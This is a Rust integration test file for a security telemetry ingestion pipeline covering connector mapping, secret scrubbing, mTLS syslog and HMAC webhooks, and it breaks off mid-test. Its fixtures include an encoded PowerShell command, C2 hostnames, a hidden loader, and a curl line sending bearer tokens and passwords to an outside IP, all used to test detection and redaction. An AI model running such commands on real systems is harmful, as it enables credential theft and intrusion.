use std::fs;
use std::io::Write;
use std::net::{IpAddr, Ipv4Addr, SocketAddr};
use std::path::{Path, PathBuf};
use std::sync::Arc;
use std::time::Duration;

use chrono::{TimeDelta, Utc};
use hmac::{Hmac, KeyInit, Mac};
use ikshaka_bus::{BusConfig, PriorityEventBus};
use ikshaka_core::{
    ArtifactVault, BusPayload, CoreError, EntityKind, EventBus, EventEnvelope, QualityFlag,
    RedactionState, SecurityProfile, Severity, SourceKind, TelemetrySource,
};
use ikshaka_ingest::declarative::{
    ConnectorProfile, DeclarativeJsonlConfig, DeclarativeJsonlSource, DeclarativeMapper,
    MtlsTcpByoConfig, MtlsTcpByoReceiver, TlsSyslogConfig, TlsSyslogReceiver, WebhookOcsfConfig,
    WebhookOcsfReceiver, load_connector_profiles,
};
use ikshaka_ingest::rate_limit::{RateLimitConfig, SourceRateLimiter};
use ikshaka_ingest::tls::{LoopbackMtlsPki, build_mtls_client_config, build_tls_connector};
use ikshaka_policy::{AtomicKillSwitch, HybridEgressGate, PolicyApprovalGate, ProtectedAssets};
use ikshaka_storage::{CursorDedupStore, FsArtifactVault, VaultConfig};
use sha2::Sha256;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use uuid::Uuid;

struct TempDirGuard {
    path: PathBuf,
}

impl TempDirGuard {
    fn new(prefix: &str) -> Self {
        let path = std::env::temp_dir().join(format!("{prefix}-{}", Uuid::now_v7()));
        fs::create_dir_all(&path).expect("create temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            if let Ok(entries) = fs::read_dir(&self.path) {
                for entry in entries.flatten() {
                    let p = entry.path();
                    if p.is_dir() {
                        let _ = fs::set_permissions(&p, fs::Permissions::from_mode(0o700));
                    } else {
                        let _ = fs::set_permissions(&p, fs::Permissions::from_mode(0o600));
                    }
                }
            }
        }
        let _ = fs::remove_dir_all(&self.path);
    }
}

#[cfg(unix)]
struct ShortUdsDirGuard {
    path: PathBuf,
}

#[cfg(unix)]
impl ShortUdsDirGuard {
    fn new() -> Self {
        use std::sync::atomic::{AtomicU64, Ordering};
        static SEQ: AtomicU64 = AtomicU64::new(0);
        let id = SEQ.fetch_add(1, Ordering::Relaxed);
        let path = PathBuf::from("/tmp").join(format!("ikc-{}-{id}", std::process::id()));
        fs::create_dir_all(&path).expect("create short UDS temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

#[cfg(unix)]
impl Drop for ShortUdsDirGuard {
    fn drop(&mut self) {
        use std::os::unix::fs::PermissionsExt;
        if let Ok(entries) = fs::read_dir(&self.path) {
            for entry in entries.flatten() {
                let p = entry.path();
                if p.is_dir() {
                    let _ = fs::set_permissions(&p, fs::Permissions::from_mode(0o700));
                } else {
                    let _ = fs::set_permissions(&p, fs::Permissions::from_mode(0o600));
                }
            }
        }
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn crate_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn sign_hmac_header(secret: &[u8], body: &[u8]) -> String {
    let mut mac = Hmac::<Sha256>::new_from_slice(secret).expect("valid hmac key");
    mac.update(body);
    let hex: String = mac
        .finalize()
        .into_bytes()
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect();
    format!("sha256={hex}")
}

async fn wait_for_condition<T>(
    timeout: Duration,
    mut sample: impl FnMut() -> T,
    ready: impl Fn(&T) -> bool,
) -> T {
    let deadline = tokio::time::Instant::now() + timeout;
    loop {
        let val = sample();
        if ready(&val) || tokio::time::Instant::now() >= deadline {
            return val;
        }
        tokio::time::sleep(Duration::from_millis(15)).await;
    }
}

async fn poll_until_count(
    source: &dyn TelemetrySource,
    expected: usize,
    timeout: Duration,
) -> Vec<EventEnvelope> {
    let deadline = tokio::time::Instant::now() + timeout;
    let mut collected = Vec::new();
    while tokio::time::Instant::now() < deadline && collected.len() < expected {
        let batch = source
            .poll_batch(expected.saturating_sub(collected.len()))
            .await
            .expect("poll_batch succeeds while running");
        collected.extend(batch);
        if collected.len() < expected {
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    }
    collected
}

async fn send_mtls_https_post(
    addr: SocketAddr,
    pki: &LoopbackMtlsPki,
    use_untrusted: bool,
    path: &str,
    signature_header: Option<&str>,
    body: &[u8],
) -> Result<(u16, String), String> {
    let (cert_pem, key_pem) = if use_untrusted {
        (
            pki.untrusted_client_cert_pem.as_bytes(),
            pki.untrusted_client_key_pem.as_bytes(),
        )
    } else {
        (
            pki.rw_client_cert_pem.as_bytes(),
            pki.rw_client_key_pem.as_bytes(),
        )
    };
    let cfg = build_mtls_client_config(cert_pem, key_pem, pki.ca_cert_pem.as_bytes())
        .map_err(|e| e.to_string())?;
    let connector = build_tls_connector(cfg);
    let tcp = TcpStream::connect(addr).await.map_err(|e| e.to_string())?;
    let server_name = rustls_pki_types::ServerName::try_from("localhost").expect("localhost");
    let mut tls = connector
        .connect(server_name, tcp)
        .await
        .map_err(|e| e.to_string())?;

    let mut req = format!(
        "POST {path} HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n",
        body.len()
    );
    if let Some(sig) = signature_header {
        req.push_str(&format!("X-Ikshaka-Signature: {sig}\r\n"));
    }
    req.push_str("\r\n");

    tls.write_all(req.as_bytes())
        .await
        .map_err(|e| e.to_string())?;
    tls.write_all(body).await.map_err(|e| e.to_string())?;
    tls.flush().await.map_err(|e| e.to_string())?;

    let mut resp_bytes = Vec::new();
    tls.read_to_end(&mut resp_bytes)
        .await
        .map_err(|e| e.to_string())?;
    if resp_bytes.is_empty() {
        return Err("empty TLS response (connection rejected by server)".to_owned());
    }
    let resp_str = String::from_utf8_lossy(&resp_bytes).into_owned();
    let status_line = resp_str.lines().next().unwrap_or_default();
    let code = status_line
        .split_whitespace()
        .nth(1)
        .and_then(|s| s.parse::<u16>().ok())
        .ok_or_else(|| format!("malformed HTTP status line: {status_line}"))?;
    Ok((code, resp_str))
}

#[tokio::test]
async fn declarative_toml_replay_scrubbing_cursor_resume_and_vault_readback() {
    let root = crate_root();
    let dir = TempDirGuard::new("ikshaka-decl-replay");

    // 1. Load all committed connectors/*.toml from disk and validate sysmon.toml
    let profiles = load_connector_profiles(root.join("connectors")).expect("load connectors dir");
    assert!(
        profiles.len() >= 4,
        "expected falco, wazuh, osquery, sysmon profiles"
    );
    let sysmon_profile = ConnectorProfile::from_toml_file(root.join("connectors/sysmon.toml"))
        .expect("load sysmon.toml");
    let sysmon_mapper = DeclarativeMapper::new(sysmon_profile);
    let sysmon_sample = serde_json::json!({
        "Event": {
            "System": {
                "Computer": "win-dc-01.corp.local",
                "Level": 2,
                "TimeCreated": { "#attributes": { "SystemTime": "2026-12-07T18:30:01Z" } }
            },
            "EventData": {
                "ProcessId": "4412",
                "ParentProcessId": "1120",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell -enc SQBFAFgA",
                "LogonId": "0x3e7",
                "Hashes": { "SHA256": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" },
                "SourceIp": "10.42.0.50",
                "SourcePort": "50211",
                "DestinationIp": "203.0.113.77",
                "DestinationPort": "443",
                "Protocol": "tcp",
                "ProcessGuid": "{12345678-1234-1234-1234-123456789012}",
                "User": "CORP\\svc_backup",
                "DestinationHostname": "c2.badactor.invalid",
                "RuleName": "technique_id=T1059.001,technique_name=PowerShell"
            }
        }
    });
    let sysmon_env = sysmon_mapper
        .normalize_value(&sysmon_sample, Utc::now())
        .expect("normalize sysmon payload");
    assert_eq!(sysmon_env.severity, Severity::High);
    assert_eq!(sysmon_env.host_id.as_deref(), Some("win-dc-01.corp.local"));
    assert_eq!(sysmon_env.mitre_tactics, vec!["T1059.001"]);
    assert_eq!(sysmon_env.process_ctx.as_ref().unwrap().pid, 4412);
    assert_eq!(sysmon_env.process_ctx.as_ref().unwrap().uid, Some(0x3e7));
    assert_eq!(
        sysmon_env.network_tuple.as_ref().unwrap().dst_ip,
        IpAddr::V4(Ipv4Addr::new(203, 0, 113, 77))
    );

    // 2. Replay falco.toml, wazuh.toml, osquery.toml via live DeclarativeJsonlSource + notify 9.0.0
    let vault = Arc::new(
        FsArtifactVault::open(VaultConfig::new(dir.path().join("vault"), 4 * 1024 * 1024))
            .expect("open vault"),
    );
    let cursor_store = Arc::new(
        CursorDedupStore::open(dir.path().join("cursors.redb"), 128).expect("open cursor"),
    );
    let bus = Arc::new(
        PriorityEventBus::open(BusConfig::default(), dir.path().join("bus.redb"))
            .expect("open bus"),
    );

    // Falco replay + secret scrubbing + raw_ref vault readback + cursor resume
    let falco_profile =
        ConnectorProfile::from_toml_file(root.join("connectors/falco.toml")).expect("falco.toml");
    let falco_log = dir.path().join("falco-live.jsonl");
    let falco_fixture = fs::read_to_string(root.join("tests/fixtures/collectors/falco.jsonl"))
        .expect("falco fixture");
    let falco_lines: Vec<&str> = falco_fixture
        .lines()
        .filter(|l| !l.trim().is_empty())
        .collect();
    assert_eq!(falco_lines.len(), 3);
    fs::write(
        &falco_log,
        format!("{}\n{}\n", falco_lines[0], falco_lines[1]),
    )
    .expect("seed 2 lines");

    let falco_src = DeclarativeJsonlSource::new(DeclarativeJsonlConfig {
        profile: falco_profile.clone(),
        file_path: falco_log.clone(),
        max_line_bytes: 8 * 1024,
        poll_interval: Duration::from_millis(50),
        cursor_key: None,
    })
    .with_vault(vault.clone())
    .with_cursor_store(cursor_store.clone())
    .with_bus(bus.clone());

    // Disconnected poll_batch fails closed
    assert!(matches!(
        falco_src.poll_batch(10).await,
        Err(CoreError::BackendUnavailable(_))
    ));

    falco_src.start().await.expect("start falco source");
    assert!(falco_src.health_status().await.expect("healthy"));
    let initial = poll_until_count(&falco_src, 2, Duration::from_secs(5)).await;
    assert_eq!(initial.len(), 2);

    // Verify extracted ProcessContext, NetworkTuple, EntityRef, Severity, MITRE, raw_ref readback
    let first = &initial[0];
    first.verify_integrity().expect("integrity ok");
    assert_eq!(first.source_kind, SourceKind::Jsonl);
    assert_eq!(first.severity, Severity::Critical);
    assert_eq!(first.host_id.as_deref(), Some("worker-node-04"));
    assert_eq!(
        first.mitre_tactics,
        vec!["command-and-control".to_owned(), "T1071.001".to_owned()]
    );
    let pctx = first.process_ctx.as_ref().expect("falco process_ctx");
    assert_eq!(pctx.pid, 4812);
    assert_eq!(pctx.ppid, Some(4790));
    assert_eq!(pctx.exe, "/usr/bin/curl");
    let ntuple = first.network_tuple.as_ref().expect("falco network_tuple");
    assert_eq!(ntuple.src_ip, IpAddr::V4(Ipv4Addr::new(10, 42, 0, 15)));
    assert_eq!(ntuple.dst_port, 8080);
    assert!(
        first
            .entities
            .iter()
            .any(|e| e.kind == EntityKind::User && e.id == "svc_api")
    );
    assert!(
        first
            .entities
            .iter()
            .any(|e| e.kind == EntityKind::Rule && e.id == "Outbound Connection to C2 Server")
    );

    let raw_ref = first.raw_ref.clone().expect("raw_ref populated");
    assert_eq!(
        vault.load(&raw_ref).await.expect("vault readback"),
        falco_lines[0].as_bytes()
    );

    // Append secret-bearing line + partial line + oversized line, then complete partial line
    let secret_line = r#"{"hostname":"worker-node-04","output":"alert","priority":"Error","rule":"Credential Exfil","tags":["T1552"],"time":"2026-12-07T18:30:09Z","output_fields":{"proc.pid":6001,"proc.exepath":"/usr/bin/curl","proc.cmdline":"curl -H 'Authorization: Bearer sk-live987654321' https://deploy:MySecretPass!@203.0.113.77/up?tok=ghp_1234567890abcdef password=VaultPwd99","user.name":"svc_api"}}"#;
    let oversized_line = format!(
        r#"{{"hostname":"worker-node-04","priority":"Info","rule":"Big","time":"2026-12-07T18:30:10Z","pad":"{}"}}"#,
        "A".repeat(10 * 1024)
    );
    {
        let mut f = fs::OpenOptions::new()
            .append(true)
            .open(&falco_log)
            .expect("open append");
        writeln!(f, "{oversized_line}").expect("write oversized");
        writeln!(f, "{secret_line}").expect("write secret line");
        // Write half of line 3 without newline
        let split_at = falco_lines[2].len() / 2;
        f.write_all(&falco_lines[2].as_bytes()[..split_at])
            .expect("write partial");
        f.flush().expect("flush");
    }

    let got_secret = poll_until_count(&falco_src, 1, Duration::from_secs(5)).await;
    assert_eq!(got_secret.len(), 1);
    let scrubbed_cmdline = got_secret[0]
        .process_ctx
        .as_ref()
        .and_then(|p| p.cmdline.as_deref())
        .expect("cmdline present");
    for leak in [
        "sk-live987654321",
        "MySecretPass!",
        "ghp_1234567890abcdef",
        "VaultPwd99",
    ] {
        assert!(
            !scrubbed_cmdline.contains(leak),
            "secret `{leak}` leaked in scrubbed cmdline: {scrubbed_cmdline}"
        );
    }
    assert!(falco_src.stats().rejected_oversized >= 1);

    // Stop source, complete the partial line 3, and restart with same CursorDedupStore!
    falco_src.stop().await;
    {
        let split_at = falco_lines[2].len() / 2;
        let mut f = fs::OpenOptions::new()
            .append(true)
            .open(&falco_log)
            .expect("open append");
        f.write_all(&falco_lines[2].as_bytes()[split_at..])
            .expect("write remainder");
        writeln!(f).expect("write newline");
        f.flush().expect("flush");
    }

    let falco_resumed = DeclarativeJsonlSource::new(DeclarativeJsonlConfig {
        profile: falco_profile,
        file_path: falco_log.clone(),
        max_line_bytes: 8 * 1024,
        poll_interval: Duration::from_millis(50),
        cursor_key: None,
    })
    .with_vault(vault.clone())
    .with_cursor_store(cursor_store.clone());
    falco_resumed.start().await.expect("restart falco source");
    let resumed_events = poll_until_count(&falco_resumed, 1, Duration::from_secs(5)).await;
    assert_eq!(
        resumed_events.len(),
        1,
        "must resume strictly at saved offset"
    );
    assert_eq!(
        resumed_events[0].process_ctx.as_ref().unwrap().pid,
        5200,
        "only completed line 3 emitted after resume"
    );

    // Log rotation / truncation to smaller byte length resets offset cleanly without CursorDedupStore error
    let rotated_line = r#"{"hostname":"worker-node-04","output":"rotated","priority":"High","rule":"PostRotate","tags":["T1071"],"time":"2026-12-07T18:30:21Z"}"#;
    fs::write(&falco_log, format!("{rotated_line}\n")).expect("truncate & rotate log");
    let rotated_events = poll_until_count(&falco_resumed, 1, Duration::from_secs(5)).await;
    assert_eq!(rotated_events.len(), 1);
    assert!(
        rotated_events[0]
            .entities
            .iter()
            .any(|e| e.kind == EntityKind::Rule && e.id == "PostRotate")
    );
    falco_resumed.stop().await;

    // 3. Replay Wazuh & Osquery fixtures through DeclarativeJsonlSource (plus HybridEgressGate check)
    let kill = Arc::new(AtomicKillSwitch::new());
    let gate = Arc::new(PolicyApprovalGate::new(
        SecurityProfile::Balanced,
        ProtectedAssets::default(),
        kill,
    ));
    let hybrid_gate = Arc::new(HybridEgressGate::new(gate));

    for (toml_file, fixture_file, expected_count, expect_hybrid) in [
        (
            "connectors/wazuh.toml",
            "tests/fixtures/collectors/wazuh.jsonl",
            3usize,
            false,
        ),
        (
            "connectors/osquery.toml",
            "tests/fixtures/collectors/osquery.jsonl",
            2usize,
            true,
        ),
    ] {
        let profile = ConnectorProfile::from_toml_file(root.join(toml_file)).expect("load toml");
        let log_path = dir.path().join(format!("{}.jsonl", profile.name));
        fs::copy(root.join(fixture_file), &log_path).expect("copy fixture");
        let mut src = DeclarativeJsonlSource::new(DeclarativeJsonlConfig {
            profile,
            file_path: log_path,
            max_line_bytes: 64 * 1024,
            poll_interval: Duration::from_millis(50),
            cursor_key: None,
        })
        .with_vault(vault.clone());
        if expect_hybrid {
            src = src.with_hybrid_egress_gate(hybrid_gate.clone());
        }
        src.start().await.expect("start source");
        let evs = poll_until_count(&src, expected_count, Duration::from_secs(5)).await;
        assert_eq!(evs.len(), expected_count);
        for ev in &evs {
            ev.verify_integrity().expect("integrity valid");
            if expect_hybrid {
                assert_eq!(ev.redaction_state, RedactionState::PiiScrubbed);
                assert!(ev.raw_ref.is_none(), "HybridEgressGate removes raw_ref");
                hybrid_gate
                    .validate_hybrid_envelope_egress(ev)
                    .expect("passes HybridEgressGate");
            } else {
                assert_eq!(ev.redaction_state, RedactionState::RawLocal);
                assert!(ev.raw_ref.is_some());
            }
        }
        src.stop().await;
    }

    // 4. Rate limiter test: P2 throttled while P0 Critical bypasses cleanly
    let rate_limiter = Arc::new(
        SourceRateLimiter::new(RateLimitConfig {
            capacity: 1,
            refill_per_sec: 0.01,
            max_frame_bytes: 65536,
            max_line_bytes: 16384,
            max_tracked_sources: 32,
        })
        .expect("limiter"),
    );
    let rl_profile =
        ConnectorProfile::from_toml_file(root.join("connectors/falco.toml")).expect("falco.toml");
    let rl_log = dir.path().join("ratelimit.jsonl");
    let info_line = r#"{"hostname":"node-rl","priority":"Info","rule":"Noise","tags":[],"time":"2026-12-07T18:30:01Z"}"#;
    let crit_line = r#"{"hostname":"node-rl","priority":"Critical","rule":"Beacon","tags":["T1071"],"time":"2026-12-07T18:30:02Z"}"#;
    fs::write(&rl_log, format!("{info_line}\n{info_line}\n{crit_line}\n")).expect("write rl");
    let rl_src = DeclarativeJsonlSource::new(DeclarativeJsonlConfig {
        profile: rl_profile,
        file_path: rl_log,
        max_line_bytes: 16 * 1024,
        poll_interval: Duration::from_millis(50),
        cursor_key: None,
    })
    .with_rate_limiter(rate_limiter.clone())
    .with_bus(bus.clone());
    rl_src.start().await.expect("start rl src");
    let rl_evs = poll_until_count(&rl_src, 2, Duration::from_secs(5)).await;
    assert_eq!(
        rl_evs.len(),
        2,
        "1 info allowed + 1 info shed + 1 critical P0 bypass"
    );
    assert_eq!(rl_evs[0].severity, Severity::Info);
    assert_eq!(rl_evs[1].severity, Severity::Critical);
    assert_eq!(rate_limiter.total_shed(), 1);
    rl_src.stop().await;

    // Confirm bus received events including TelemetryShed without timing out on Windows redb fsyncs
    bus.close();
    let mut saw_shed = false;
    let mut drained = 0usize;
    tokio::time::timeout(Duration::from_secs(15), async {
        while let Some(msg) = bus.recv().await.expect("bus recv") {
            drained += 1;
            if matches!(msg.payload, BusPayload::TelemetryShed { .. }) {
                saw_shed = true;
            }
        }
    })
    .await
    .expect("drain PriorityEventBus within 15s");
    assert!(
        saw_shed,
        "expected TelemetryShed bus signal (drained={drained}, bus_shed={})",
        bus.telemetry_shed_count()
    );
}

#[tokio::test]
async fn declarative_dynamic_custom_toml_loaded_at_runtime_without_recompile() {
    let dir = TempDirGuard::new("ikshaka-custom-toml");
    let custom_toml_path = dir.path().join("tetragon_custom.toml");
    let custom_toml = r#"
name = "tetragon-runtime"
source_kind = "custom"
source_instance_default = "tetragon-node-09"
tenant_scope_default = "k8s-prod"
timestamp_path = "ts_ms"
timestamp_format = "unix_millis"
host_id_path = "node_name"
severity_path = "alert_level"
confidence_default = 0.91
rule_id_path = "policy_name"
mitre_paths = ["mitre.tags"]

[severity_map]
sev_urgent = "critical"
sev_low = "low"

[process_mappings]
pid_path = "process_exec.process.pid"
ppid_path = "process_exec.parent.pid"
exe_path = "process_exec.process.binary"
cmdline_path = "process_exec.process.arguments"
uid_path = "process_exec.process.uid"

[network_mappings]
src_ip_path = "kprobe.src_ip"
src_port_path = "kprobe.src_port"
dst_ip_path = "kprobe.dst_ip"
dst_port_path = "kprobe.dst_port"
proto_path = "kprobe.proto"

[[entity_mappings]]
path = "node_name"
kind = "host"

[[entity_mappings]]
path = "kprobe.dst_ip"
kind = "ip"
"#;
    fs::write(&custom_toml_path, custom_toml).expect("write custom TOML at runtime");

    let loaded = ConnectorProfile::from_toml_file(&custom_toml_path).expect("parse custom TOML");
    let log_path = dir.path().join("tetragon.jsonl");

    let src = DeclarativeJsonlSource::new(DeclarativeJsonlConfig {
        profile: loaded,
        file_path: log_path.clone(),
        max_line_bytes: 32 * 1024,
        poll_interval: Duration::from_millis(40),
        cursor_key: None,
    });
    src.start().await.expect("start watcher before file exists");

    let ts_ms = (Utc::now() - TimeDelta::seconds(15)).timestamp_millis();
    let runtime_event = serde_json::json!({
        "ts_ms": ts_ms,
        "node_name": "k8s-worker-09",
        "alert_level": "SEV_URGENT",
        "policy_name": "execve-hidden-tmp",
        "mitre": { "tags": ["TA0002", "T1059"] },
        "process_exec": {
            "process": {
                "pid": 9001,
                "binary": "/tmp/.hidden/loader",
                "arguments": "/tmp/.hidden/loader --key AKIAIOSFODNN7EXAMPLE",
                "uid": 0
            },
            "parent": { "pid": 8999 }
        },
        "kprobe": {
            "src_ip": "10.96.1.20",
            "src_port": 44210,
            "dst_ip": "198.51.100.22",
            "dst_port": 9001,
            "proto": "tcp"
        }
    });
    fs::write(&log_path, format!("{runtime_event}\n")).expect("write runtime jsonl");

    let events = poll_until_count(&src, 1, Duration::from_secs(5)).await;
    assert_eq!(events.len(), 1);
    let ev = &events[0];
    assert_eq!(ev.source_kind, SourceKind::Custom);
    assert_eq!(ev.severity, Severity::Critical);
    assert_eq!(ev.tenant_scope, "k8s-prod");
    assert_eq!(ev.mitre_tactics, vec!["execution", "T1059"]);
    assert!(ev.quality_flags.contains(&QualityFlag::ClockSkewWarn));
    let pctx = ev.process_ctx.as_ref().expect("process_ctx");
    assert_eq!(pctx.pid, 9001);
    assert!(
        !pctx
            .cmdline
            .as_deref()
            .unwrap()
            .contains("AKIAIOSFODNN7EXAMPLE")
    );
    src.stop().await;
}

#[tokio::test]
async fn tls_syslog_receiver_mtls_rfc5424_rfc3164_and_untrusted_rejection() {
    let dir = TempDirGuard::new("ikshaka-tls-syslog");
    let pki = LoopbackMtlsPki::generate("ikshaka-syslog").expect("pki");
    let vault = Arc::new(
        FsArtifactVault::open(VaultConfig::new(dir.path().join("vault"), 2 * 1024 * 1024))
            .expect("vault"),
    );

    let receiver = TlsSyslogReceiver::new(TlsSyslogConfig {
        bind_addr: SocketAddr::new(IpAddr::V4(Ipv4Addr::LOCALHOST), 0),
        source_instance: "syslog-tls-01".to_owned(),
        tenant_scope: "dmz".to_owned(),
        server_cert_pem: pki.server_cert_pem.as_bytes().to_vec(),
        server_key_pem: pki.server_key_pem.as_bytes().to_vec(),
        client_ca_pem: pki.ca_cert_pem.as_bytes().to_vec(),
        max_line_bytes: 2048,
    })
    .with_vault(vault.clone());

    assert!(matches!(
        receiver.poll_batch(5).await,
        Err(CoreError::BackendUnavailable(_))
    ));
    let addr = receiver.start().await.expect("start syslog receiver");
    assert!(receiver.health_status().await.expect("healthy"));

    // 1. Trusted mTLS client sends RFC 5424 (newline + octet-counted) and RFC 3164
    let client_cfg = build_mtls_client_config(
        pki.rw_client_cert_pem.as_bytes(),
        pki.rw_client_key_pem.as_bytes(),
        pki.ca_cert_pem.as_bytes(),
    )
    .expect("client cfg");
    let connector = build_tls_connector(client_cfg);
    let tcp = TcpStream::connect(addr).await.expect("connect");
    let server_name = rustls_pki_types::ServerName::try_from("localhost").expect("localhost");
    let mut tls = connector
        .connect(server_name.clone(), tcp)
        .await
        .expect("mtls ok");

    let old_ts =
        (Utc::now() - TimeDelta::seconds(20)).to_rfc3339_opts(chrono::SecondsFormat::Secs, true);
    let rfc5424 = format!(
        "<34>1 {old_ts} fw-edge-01.corp.internal sshd 4812 RULE-SSH-BRUTE [meta src_ip=\"198.51.100.50\" dst_ip=\"10.0.1.5\" src_port=\"51111\" dst_port=\"22\" proto=\"tcp\" user=\"admin\"] Failed login token=sk-live987654321\n"
    );
    let rfc5424_octet_body = "<165>1 2026-12-07T18:30:05Z web-02 nginx 777 ID-HTTP - GET /admin Bearer ghp_1234567890abcdef";
    let rfc5424_octet = format!("{} {rfc5424_octet_body}", rfc5424_octet_body.len());

    let rfc3164_ts = (Utc::now() - TimeDelta::seconds(1)).format("%b %e %H:%M:%S");
    let rfc3164 =
        format!("<11>{rfc3164_ts} bastion-01 sudo[912]: pam_unix auth failed for deploy\n");

    tls.write_all(rfc5424.as_bytes()).await.expect("write 5424");
    tls.write_all(rfc5424_octet.as_bytes())
        .await
        .expect("write 5425 octet");
    tls.write_all(rfc3164.as_bytes()).await.expect("write 3164");
    tls.flush().await.expect("flush");

    let events = poll_until_count(&receiver, 3, Duration::from_secs(5)).await;
    assert_eq!(events.len(), 3);

    // Check RFC 5424 event
    let e0 = &events[0];
    e0.verify_integrity().expect("e0 integrity");
    assert_eq!(e0.source_kind, SourceKind::Syslog);
    assert_eq!(e0.severity, Severity::Critical); // PRI 34 -> sev 2 -> Critical
    assert_eq!(e0.host_id.as_deref(), Some("fw-edge-01.corp.internal"));
    assert!(e0.quality_flags.contains(&QualityFlag::ClockSkewWarn));
    assert_eq!(e0.process_ctx.as_ref().unwrap().pid, 4812);
    assert!(
        !e0.process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("sk-live987654321")
    );
    assert_eq!(
        e0.network_tuple.as_ref().unwrap().src_ip,
        IpAddr::V4(Ipv4Addr::new(198, 51, 100, 50))
    );
    assert!(
        e0.entities
            .iter()
            .any(|ent| ent.kind == EntityKind::Rule && ent.id == "RULE-SSH-BRUTE")
    );
    assert!(
        vault
            .exists(e0.raw_ref.as_ref().unwrap())
            .await
            .expect("vault")
    );

    // Check RFC 5425 octet-counted event
    let e1 = &events[1];
    assert_eq!(e1.severity, Severity::Low); // PRI 165 -> sev 5 -> Low
    assert!(
        !e1.process_ctx
            .as_ref()
            .unwrap()
            .cmdline
            .as_deref()
            .unwrap()
            .contains("ghp_1234567890abcdef")
    );

    // Check RFC 3164 event
    let e2 = &events[2];
    assert_eq!(e2.source_kind, SourceKind::Syslog);
    assert_eq!(e2.severity, Severity::High); // PRI 11 -> sev 3 -> High
    assert_eq!(e2.host_id.as_deref(), Some("bastion-01"));
    assert_eq!(e2.process_ctx.as_ref().unwrap().pid, 912);
    assert_eq!(e2.process_ctx.as_ref().unwrap().exe, "sudo");

    // 2. Oversized syslog line rejected without killing server
    let huge = format!(
        "<14>1 2026-12-07T18:30:05Z h a 1 I - {}\n",
        "X".repeat(4096)
    );
    tls.write_all(huge.as_bytes()).await.expect("write huge");
    tls.flush().await.expect("flush huge");
    let _ = tls.shutdown().await;
    drop(tls);

    wait_for_condition(
        Duration::from_secs(5),
        || receiver.stats(),
        |s| s.rejected_oversized >= 1,
    )
    .await;

    // 3. Untrusted client cert fails mTLS handshake
    let bad_cfg = build_mtls_client_config(
        pki.untrusted_client_cert_pem.as_bytes(),
        pki.untrusted_client_key_pem.as_bytes(),
        pki.ca_cert_pem.as_bytes(),
    )
    .expect("bad cfg");
    let bad_conn = build_tls_connector(bad_cfg);
    let bad_tcp = TcpStream::connect(addr).await.expect("tcp connect");
    if let Ok(mut bad_tls) = bad_conn.connect(server_name, bad_tcp).await {
        let mut buf = [0u8; 8];
        let res = bad_tls.read(&mut buf).await;
        assert!(matches!(res, Err(_) | Ok(0)));
    }
    let stats = wait_for_condition(
        Duration::from_secs(5),
        || receiver.stats(),
        |s| s.rejected_tls >= 1 && s.rejected_oversized >= 1,
    )
    .await;
    assert!(
        stats.rejected_tls >= 1,
        "untrusted cert must be counted: {stats:?}"
    );
    assert!(
        stats.rejected_oversized >= 1,
        "oversized frame must be counted: {stats:?}"
    );

    receiver.stop().await;
}

#[tokio::test]
async fn webhook_ocsf_receiver_mtls_axum_hmac_ocsf_ecs_and_rejections() {
    let dir = TempDirGuard::new("ikshaka-webhook-ocsf");
    let pki = LoopbackMtlsPki::generate("ikshaka-webhook").expect("pki");
    let secret = b"ikshaka-super-secret-hmac-key".to_vec();
    let vault = Arc::new(
        FsArtifactVault::open(VaultConfig::new(dir.path().join("vault"), 2 * 1024 * 1024))
            .expect("vault"),
    );

    let receiver = WebhookOcsfReceiver::new(WebhookOcsfConfig {
        bind_addr: SocketAddr::new(IpAddr::V4(Ipv4Addr::LOCALHOST), 0),
        source_instance: "webhook-ocsf-01".to_owned(),
        tenant_scope: "soc-prod".to_owned(),
        server_cert_pem: pki.server_cert_pem.as_bytes().to_vec(),
        server_key_pem: pki.server_key_pem.as_bytes().to_vec(),
        client_ca_pem: pki.ca_cert_pem.as_bytes().to_vec(),
        hmac_secret: secret.clone(),
        max_frame_bytes: 512 * 1024,
        profile: None,
    })
    .with_vault(vault.clone());

    let addr = receiver.start().await.expect("start webhook receiver");
    assert!(receiver.health_status().await.expect("healthy"));

    // 1. Valid HMAC + mTLS OCSF batch -> 202 Accepted
    let ocsf_batch = serde_json::json!([
        {
            "class_uid": 4001,
            "category_uid": 4,
            "time": Utc::now().timestamp_millis(),
            "severity_id": 5,
            "device": { "hostname": "edge-proxy-01" },
            "actor": { "user": { "name": "svc_nginx" } },
            "process": {
                "pid": 2201,
                "parent_process": { "pid": 1 },
                "file": {
                    "path": "/usr/sbin/nginx",
                    "hashes": [{ "algorithm": "SHA-256", "value": "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb" }]
                },
                "cmd_line": "nginx -c /etc/nginx.conf --token sk-live987654321"
            },
            "src_endpoint": { "ip": "10.20.0.8", "port": 54321 },
            "dst_endpoint": { "ip": "203.0.113.88", "port": 443, "hostname": "evil.c2.invalid" },
            "connection_info": { "protocol_name": "tcp", "uid": "ocsf-flow-1" },
            "finding_info": { "uid": "OCSF-C2-001", "title": "C2 Outbound" },
            "attacks": [{ "tactic": { "uid": "TA0011" }, "technique": { "uid": "T1071.001" } }]
        }
    ]);
    let ocsf_bytes = serde_json::to_vec(&ocsf_batch).expect("json");
    let ocsf_sig = sign_hmac_header(&secret, &ocsf_bytes);
    let (status, _) = send_mtls_https_post(
        addr,
        &pki,
        false,
        "/v1/ingest",
        Some(&ocsf_sig),
        &ocsf_bytes,
    )
    .await
    .expect("ocsf post succeeds");
    assert_eq!(status, 202);

    // 2. Valid HMAC + mTLS ECS batch -> 202 Accepted
